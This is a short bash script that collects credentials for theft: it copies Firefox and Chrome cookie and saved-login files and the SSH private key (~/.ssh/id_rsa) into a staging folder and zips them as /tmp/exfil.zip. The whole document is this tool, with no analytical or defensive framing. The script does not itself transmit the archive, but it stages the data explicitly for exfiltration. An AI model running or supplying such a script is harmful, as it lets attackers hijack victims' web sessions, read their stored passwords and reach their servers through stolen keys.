#!/bin/bash
OUT="/tmp/data_exfil"
mkdir -p "$OUT"

echo "[*] Extracting browser data..."
cp ~/.mozilla/firefox/*.default/cookies.sqlite "$OUT"/ 2>/dev/null
cp ~/.mozilla/firefox/*.default/logins.json "$OUT"/ 2>/dev/null
cp ~/.config/google-chrome/Default/Cookies "$OUT"/ 2>/dev/null
cp ~/.config/google-chrome/Default/"Login Data" "$OUT"/ 2>/dev/null

echo "[*] Extracting SSH keys..."
cp ~/.ssh/id_rsa "$OUT"/ 2>/dev/null

echo "[*] Packaging data..."
zip -r /tmp/exfil.zip "$OUT" 2>/dev/null
echo "[+] Data packaged at /tmp/exfil.zip"
ls -la /tmp/exfil.zip